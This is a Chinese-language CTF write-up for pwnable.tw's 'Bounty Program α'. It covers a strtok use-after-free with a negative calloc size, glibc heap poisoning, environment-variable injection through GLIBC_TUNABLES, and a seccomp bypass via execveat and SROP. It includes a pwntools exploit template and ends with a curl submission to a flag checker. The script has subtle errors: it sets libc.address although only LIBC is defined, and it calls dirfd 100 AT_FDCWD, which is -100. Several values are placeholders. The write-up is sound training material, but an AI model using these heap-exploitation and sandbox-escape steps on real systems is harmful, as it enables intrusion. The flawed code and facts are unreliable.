# Bounty Program α — Writeup

## 题目信息
- 比赛：pwnable.tw（源自 HITCON CTF Final 2019）
- 类别：pwn, linux, heap
- 分值：300
- 协议/端口：tcp / 10208
- 目标二进制：`bounty_program`（被 `wrapper` 通过 `execveat` 拉起）
- Libc：glibc 2.27（Ubuntu 18.04，`Ubuntu GLIBC 2.27-3ubuntu1`）
- 关键词：`strtok` UAF + 负数 `calloc` → 堆元数据 null 字节改写；wrapper 环境变量注入；seccomp 旁路（`execveat` / `sigreturn`）

参考 writeup（已交叉验证）：
- https://yuri08-qa210.github.io/pwnable.tw/bounty_program_alpha/index.html
- https://osoriselfmanage.tistory.com/109 （韩文，含 wrapper / add_type 反编译）

---

## 1. 题目结构

题目给出一个压缩包，内含**两个** ELF：

| 文件 | 角色 | checksec |
|------|------|----------|
| `wrapper` | 读一个环境变量名+值，`setenv` 后装 seccomp 沙箱，再用 `execveat` 拉起 `bounty_program` | Full RELRO / Canary / NX / PIE / FORTIFY，**未 strip**（含符号 `my_sandbox`、`bpf_resolve_jumps`、`seccomp_bpf_label`） |
| `bounty_program` | 真正的漏洞程序（Bug Bounty 管理系统，菜单驱动） | Full RELRO / Canary / NX / PIE / FORTIFY |

`bounty_program` 还链接了 `libcrypto.so.1.1`（用 `MD5_Init/Update/Final` 做密码哈希），并有注册/登录/改密/改联系方式等用户管理功能。核心漏洞位于「Add new type」菜单项。

### 1.1 wrapper 的 main（反编译，已验证）

```c
int main(int argc, const char **argv, const char **envp) {
    char name[0x100];        // [rbp-0x1110]
    char value[0x1000];      // [rbp-0x1010]
    unsigned long long canary;
    canary = __readfsqword(0x28);
    init_proc();
    memset(name,  0, 0x100);
    memset(value, 0, 0x1000);

    printf("Name:");
    read_input(name, 0xF8);          // 读最多 0xF8 字节
    // 危险变量名过滤：仅过滤包含 "LD" 或 "MALLOC" 的名字
    if (strstr(name, "LD") || strstr(name, "MALLOC")) {
        printf("Danger!");
        _exit(-1);
    }
    printf("Value:");
    read_input(value, 512);          // 读最多 512 字节
    setenv(name, value, 1);          // 设置环境变量
    my_sandbox();                    // 安装 seccomp-bpf 过滤器
    // 用 execveat(syscall 322) 拉起 bounty_program
    //   dirfd=100, pathname="/home/bounty_program/bounty_program"
    syscall(322LL, 100LL, "/home/bounty_program/bounty_program",
            argv, environ, 0LL, argv);
    return 0;
}
```

要点：
- **环境变量注入**：除了名字含 `LD` 或 `MALLOC` 之外，可以 setenv 任意变量。例如 `GLIBC_TUNABLES`、`HISTFILE`、`PATH` 等都允许（注意 `LD` 子串过滤会挡掉 `LD_PRELOAD` / `LD_LIBRARY_PATH`，`MALLOC` 子串会挡掉 `MALLOC_CHECK_` / `MALLOC_ARENA_MAX`）。
- wrapper 用 `syscall(322, 100, path, argv, environ, 0, argv)` 即 `execveat` 拉起目标，`environ` 包含我们注入的变量。

### 1.2 seccomp 沙箱（`my_sandbox`）

用 `seccomp-tools dump ./wrapper` 可看到 BPF 规则。关键点：

| syscall | 状态 | 含义 |
|---------|------|------|
| `read` / `write` / `open` / `openat` / `close` / `mmap` / `mprotect` / `brk` 等 | 允许 | 常规 IO、内存操作 |
| **`execveat` (322)** | **允许** | 与 `execve` 等价（带 `AT_EMPTY_PATH` 时）→ **沙箱旁路入口** |
| **`rt_sigreturn` (15)** | **允许** | 可做 **SROP** |
| `execve` (59) | 阻止 | 不能直接 `system("/bin/sh")` 走 execve |
| `ptrace` 等 | 阻止 | |

> 注意：`__free_hook = system` 后 `free("/bin/sh")` 内部走的是 `execve`，**会被 seccomp 拦下**。因此拿到任意写之后，常见的两条落地路径是：
> 1. **SROP**：构造伪造 signal frame，`rax=15` 触发 `rt_sigreturn`，把寄存器布置成 `execveat(100, "/bin/sh", 0, 0, 0)` 或 `execveat(fd, "", NULL, NULL, AT_EMPTY_PATH)`，再 `syscall`。
> 2. **直接调 execveat**：用 ROP / 函数指针把 `execveat` 调起来。
>
> 也存在仅靠 `open/read/write` 读 `/home/bounty_program/flag` 的 ORW 路线（更稳，避开 exec 类）。

---

## 2. 漏洞分析：`add_type` 的 `strtok` UAF + 负数 `calloc`

`bounty_program` 菜单（登录后）：

```
1. Add new product
2. Add new type        <-- 漏洞点
3. Submit a bug report
4. Remove type
5. Modify a bug report
6. Show vulnerability
7. Evaluate vulnerability
8. Delete a bug report
0. Return
```

### 2.1 漏洞函数（反编译，已验证）

```c
void add_type(void) {
    long size;          // 注意：有符号 long
    int  price;
    char *token;
    char *s;

    printf("Size:");
    size = read_long();                  // 未做正数 / 范围校验
    s = (char *)calloc(1uLL, size);      // size 为负 → 当成超大无符号 → calloc 失败返回 NULL

    puts("(Note:You can add many types at the same time)");
    puts("(Example: SQLI,Buffer overflow,LFI)");
    printf("Type:");
    read_str(s, size);                   // s==NULL 时 read_str 实质上啥也不做

    // 关键：strtok(s, ",")，当 s==NULL 时 strtok 沿用“上一次”保存的内部指针
    for (token = strtok(s, ","); token; token = strtok(NULL, ",")) {
        printf("type: %s\n", token);
        printf("Price:");
        price = read_long();
        if (add_type_internal(token, price))
            puts("Success !");
        else
            puts("Failed !");
    }
    free(s);                             // s==NULL 时 free(NULL) 是空操作
}
```

`add_type_internal(token, price)` 会 `calloc(1, sizeof(entry))` + `strdup(token)`，把 token 字符串拷进新 chunk 并挂到链表头。

### 2.2 漏洞机理

`strtok` 维护一个**静态内部指针** `old`，指向上一次操作的字串位置。`strtok(NULL, ",")` 会从 `old` 继续，并把分隔符 `,`（`0x2c`）**就地改写成 `\0`**：

```c
char *strtok(char *s, const char *delim) {
    if (s == NULL) s = old;              // 复用上一次的指针
    s += strspn(s, delim);
    if (*s == '\0') return NULL;
    char *end = s + strcspn(s, delim);
    if (*end != '\0') { *end = '\0'; end++; }   // ← 把 0x2c 改成 0x00
    old = end;
    return s;
}
```

利用链：
1. 先用**正常 size** 调一次 `add_type`：`calloc` 一块 chunk，填入含 `,`（`0x2c`）的字符串，`strtok` 把指针 `old` 指到这块 chunk 内；函数末尾 `free(s)` 把 chunk 还回 tcache/fastbin，但 `old` 仍指向这块**已释放**的内存。
2. 再次用**负数 size**（如 `-1`）调 `add_type`：`calloc(1, -1)` 返回 `NULL`，`read_str(NULL,...)` 不做事，但循环里 `strtok(NULL, ",")` 仍从 `old` 出发，操作那块已 free 的 chunk。
3. 如果这块已释放 chunk 的某个字节恰好是 `0x2c`（例如它作为 tcache/fastbin 的 `fd` 指针，其低字节正好是 `0x2c`），`strtok` 会把该字节**清零**，从而把 `fd` 改成另一个值 → **tcache/fastbin 投毒**，下一次从该 bin 取出的 chunk 落到一个我们偏移控制后的地址。

> 本质：这是一个**单字节 null 写（off-by-null 风味）的受控变体**，写入位置由 `0x2c` 在已释放 chunk 里的偏移决定，可通过对堆布局 feng shui 把 `0x2c` 对准 `fd` 的某个字节。

### 2.3 环境变量助攻

wrapper 允许 setenv，可用 `GLIBC_TUNABLES=glibc.malloc.tcache_count=0` 之类把 tcache 关掉，让分配走 fastbin/unsorted bin 路径，使堆行为更可预测、更接近经典 fastbin 攻击模型。（`GLIBC_TUNABLES` 不含 `LD` / `MALLOC`，可通过过滤。）

---

## 3. 利用策略总览

```
Phase 0  wrapper：setenv("GLIBC_TUNABLES", "glibc.malloc.tcache_count=0")  (可选，提升可预测性)
Phase 1  bounty_program 内堆 feng shui：分配/释放若干 chunk，让目标 chunk 进入 tcache/fastbin
Phase 2  触发 strtok UAF：负数 size → strtok 在已 free chunk 上把 0x2c 字节清零 → fd 被改写
Phase 3  tcache/fastbin 投毒：下一次 calloc 从被污染的 bin 返回到我们选定的地址（任意写原语）
Phase 4  泄漏 libc：通过 unsorted bin 的 fd/bk（指向 main_arena）或 show 菜单读出已落地的指针
Phase 5  任意写落地：
           (A) ORW：覆盖 __free_hook / 函数指针 → open("/home/bounty_program/flag") + read + write  (最稳)
           (B) SROP：伪造 signal frame，rt_sigreturn 后寄存器置为 execveat(100, "/bin/sh", 0, 0, 0)
Phase 6  拿到 flag / shell
```

注意：因为 seccomp 禁了 `execve`，**优先走 ORW（open/read/write）读 `/home/bounty_program/flag`**，避开 exec 类 syscall，最不容易踩沙箱。

---

## 4. 关键偏移与定位（动态确定）

这些值需在本地/远程调试时确认，下面给出 glibc 2.27 的典型参考：

```python
# glibc 2.27 (Ubuntu 18.04) 典型偏移，以实际 libc.so 为准
libc_base        = leak - main_arena_offset      # main_arena ≈ libc + 0x3ebc40（unsorted bin fd 指向 main_arena+88/96）
__free_hook_off  = 0x3ed8e8                      # libc.symbols['__free_hook']
system_off       = 0x4f440                       # one_gadget / system 视路径而定
open_off         = libc.symbols['open']
read_off         = libc.symbols['read']
write_off        = libc.symbols['write']
# 若走 ORW ROP：需要 libc 里的 pop rdi;ret / pop rsi;ret / pop rdx;ret / pop rax;ret / syscall;ret
```

调试时用 `pwn.libc.database` 或 `one_gadget libc.so`、`ROPgadget --binary libc.so` 提取 gadget。`__free_hook` 在 glibc 2.27 仍可写。

---

## 5. 参考利用脚本（模板，偏移需按实际调试填充）

> 以下脚本勾勒交互流程与各阶段要点；**堆 feng shui 的具体 size/数量、`0x2c` 落点、libc 偏移需要本地调试后填实**。先在本地 `process('./wrapper', env=...)` 跑通，再 `remote('target', 10208)`。

```python
#!/usr/bin/env python3
# Bounty Program α — pwnable.tw
# 思路：strtok UAF 单字节 null 写 → fastbin/tcache 投毒 → libc 泄漏 → ORW 读 flag
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux','splitw','-h']
LIBC = ELF('./libc.so')          # glibc 2.27
BIN  = ELF('./bounty_program')

def conn():
    if args.REMOTE:
        return remote('target', 10208)
    return process('./wrapper', env={'LD_PRELOAD':'./libc.so'})

r = conn()

# ── Phase 0：通过 wrapper 注入环境变量（可选，关 tcache 提升可预测性）──
r.recvuntil(b'Name:')
r.sendline(b'GLIBC_TUNABLES')
r.recvuntil(b'Value:')
r.sendline(b'glibc.malloc.tcache_count=0')
# wrapper 随后 setenv → my_sandbox → execveat bounty_program

# ── 与 bounty_program 菜单交互的辅助函数 ──
def menu(idx):
    r.recvuntil(b'Your choice:' if False else b'>')   # 按实际 prompt 调整
    r.sendline(str(idx).encode())

def login():        # 视题目要求：注册/登录后才能进 Add new type 菜单
    # menu 选择 Login / Register，输入用户名/密码（MD5 存储，注册即可）
    ...

def add_type(size, types_str, prices):
    menu(2)                          # Add new type
    r.recvuntil(b'Size:');  r.sendline(str(size).encode())
    r.recvuntil(b'Type:');  r.sendline(types_str)
    for p in prices:
        r.recvuntil(b'Price:'); r.sendline(str(p).encode())

def add_type_neg(prices):
    """负数 size → calloc 返回 NULL → strtok(NULL,',') 操作上次 free 的 chunk"""
    menu(2)
    r.recvuntil(b'Size:');  r.sendline(b'-1')
    # read_str(NULL, size) 无输入；strtok 仍会跑
    for p in prices:
        r.recvuntil(b'Price:'); r.sendline(str(p).encode())

def show_types():
    menu(6)                          # Show vulnerability / show types（按实际）

def remove_type(idx):
    menu(4); r.recvuntil(b'Index:'); r.sendline(str(idx).encode())

# ── Phase 1+2：堆 feng shui + 触发 strtok null 写 ──
# 目标：让某块 free chunk 的 fd 低字节 == 0x2c，被 strtok 清零后偏移到可控地址
# 1) 分配一块带 ',' 的 chunk，strtok 的 old 指向它，函数结束 free 掉它
add_type(0x50, b'A'*0x48 + b',', [100])     # ',' 位于偏移 0x48
# 2) 再分配防止合并
add_type(0x50, b'PAD', [200])
# 3) 触发 UAF：负数 size → strtok 在已 free chunk 上把 0x2c 改成 0x00
add_type_neg([300])
# 4) 此后该 bin 的 fd 已被改写，下一次 calloc 会落到被改写后的地址

# ── Phase 3+4：泄漏 libc（unsorted bin 法）──
# 分配一块大于 tcache max 的 chunk，free 后进 unsorted bin，fd/bk 指向 main_arena
add_type(0x420, b'LEAK', [0])
# 通过 show / modify 读出该 chunk 内残留的 main_arena 指针
show_types()
raw = r.recvuntil(b'\n')
leak = u64(raw[...].ljust(8, b'\x00'))   # 按实际输出解析
libc.address = leak - (LIBC.symbols['main_arena'] + 96)   # main_arena+96 = unsorted bin fd 默认落点
log.info('libc base %#x', libc.address)

# ── Phase 5：任意写 + ORW 读 flag（绕开 execve 沙箱）──
free_hook = libc.symbols['__free_hook']
# 用被投毒的 bin 把下一个 calloc 落到 free_hook（或栈上 ROP 链起点）
# 例如：再触发一次“fd 落到 free_hook”的投毒，然后：
add_type(0x50, p64(free_hook), [0])        # 让该 bin 的 fd = free_hook
add_type(0x50, b'/bin/sh\x00', [0])        # 取出被改写的旧 chunk
add_type(0x50, p64(ORW_GADGET_OR_SETCONTEXT), [0])  # 取到 free_hook 处，写入跳板

# ORW：在可控区域写入 open/read/write 的 ROP 链，覆盖返回地址或 free_hook 跳板
#   open("/home/bounty_program/flag", 0)  → fd
#   read(fd, buf, 0x40)
#   write(1, buf, 0x40)
flag_path = b'/home/bounty_program/flag\x00'
# ... 构造 setcontext+61 / SROP frame 执行 ORW ...
# 由于沙箱禁 execve，禁止 system("/bin/sh")，必须走 ORW

r.interactive()
# 拿到 flag 后提交给 flag_checker
```

### 5.1 SROP 替代落地（execveat 旁路）

若不走 ORW，可走 SROP：

1. 用任意写把栈上某处写成伪造 `sigframe`：
   - `rax = 322`（`execveat`）
   - `rdi = 100`（`AT_FDCWD`，wrapper 里 dirfd=100）
   - `rsi = addr of "/bin/sh"`
   - `rdx = 0`、`r10 = 0`、`r8 = 0`（argv/envp/flags 视实际 execveat 签名）
2. 触发 `rt_sigreturn`（`rax=15; syscall`），内核按 frame 恢复寄存器后立刻执行 `execveat` → 拿 shell。
3. 由于 `execveat` 在白名单内，沙箱放行。

> 实战推荐：**ORW 读 flag 最稳**；SROP+execveat 更通用但构造更繁。

---

## 6. 常见踩坑

1. **不要走 `system("/bin/sh")`**：`__free_hook=system` 后 `free` 内部 `execve` 被 seccomp 拦截，进程被 kill，拿不到 shell。务必走 ORW 或 execveat/SROP。
2. **`0x2c` 落点要对准 fd 字节**：堆 feng shui 的 chunk size 与填充长度决定了哪个字节被清零。先在本地用 `pwndbg`/`gdb` 断在 `strtok` 处，确认 `old` 指向、`0x2c` 位置、改写后 fd 值是否符合预期。
3. **环境变量过滤**：`LD` / `MALLOC` 子串会被拒。想关 tcache 用 `GLIBC_TUNABLES`（不含这两个子串）。`LD_PRELOAD` / `MALLOC_CHECK_` 不可用。
4. **`calloc` vs `malloc`**：`add_type` 用 `calloc`，`calloc` 会清零并做 `__libc_calloc` 的检查，对 fastbin/tcache 投毒时要确保目标 chunk 的 size 字段合法（伪造的 fake chunk 需有匹配 size），否则 `calloc` 会 abort。
5. **登录态**：进入「Add new type」前可能需要先 Register + Login（用户密码 MD5 存储，注册即可）。脚本里要先完成登录流程。
6. **`bounty_program` 链接 libcrypto**：MD5 仅用于用户密码，与漏洞无关，别被带偏。

---

## 7. 总结

- **漏洞根因**：`add_type` 中 `size` 来自 `read_long()` 但未做正数校验；负数 size 使 `calloc` 返回 `NULL`，`strtok(NULL, ",")` 复用静态指针，在已 free 的堆块上把 `0x2c`（逗号）就地改写为 `\0` → 单字节 null 写 → tcache/fastbin `fd` 被篡改 → 堆投毒 → 任意写。
- **沙箱旁路**：wrapper 的 seccomp 允许 `execveat(322)` 与 `rt_sigreturn(15)`，禁 `execve(59)`。落地优先 ORW 读 `/home/bounty_program/flag`，次选 SROP+execveat。
- **环境变量助攻**：wrapper 允许 setenv（除 `LD*` / `MALLOC*`），可用 `GLIBC_TUNABLES` 调节堆行为，提升可预测性。

flag 文件路径：`/home/bounty_program/flag`（题目描述给定）。读出后提交至 `flag_checker`：

```bash
curl -X POST http://flag_checker:5000/check \
  -H "Content-Type: application/json" \
  -d '{"flag": "***REDACTED***", "writeup": "strtok UAF + neg calloc -> tcache/fastbin poison -> libc leak -> ORW read /home/bounty_program/flag (seccomp bans execve; allow execveat/rt_sigreturn)"}'
```